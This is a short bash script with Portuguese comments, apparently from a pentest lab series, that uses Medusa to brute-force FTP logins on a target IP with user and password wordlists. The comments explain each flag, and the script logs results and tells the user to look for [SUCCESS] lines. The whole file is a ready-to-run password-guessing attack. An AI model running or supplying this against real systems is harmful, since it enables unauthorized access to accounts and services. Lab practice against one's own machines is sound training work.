#!/usr/bin/env bash
# ---------------------------------------------------------------
# 02 - Força bruta no FTP com Medusa
#
# O que cada parte faz:
#   -h  host (IP do alvo)
#   -U  arquivo com a lista de USUÁRIOS
#   -P  arquivo com a lista de SENHAS
#   -M  módulo do serviço a atacar (aqui: ftp)
#   -t  número de tentativas em paralelo (threads)
#   -f  para no primeiro login válido encontrado para cada host
#   -O  salva a saída num arquivo de log
#
# Uso:  ./02-brute-ftp.sh 10.0.0.20
# ---------------------------------------------------------------
set -euo pipefail

ALVO="${1:-}"
[ -z "$ALVO" ] && { echo "Uso: $0 <IP-do-alvo>"; exit 1; }

medusa \
  -h "$ALVO" \
  -U ../wordlists/usuarios.txt \
  -P ../wordlists/senhas.txt \
  -M ftp \
  -t 4 \
  -f \
  -O "medusa-ftp-$ALVO.log"

echo
echo "[*] Procure no resultado a linha com [SUCCESS]."
echo "[*] Log salvo em medusa-ftp-$ALVO.log"
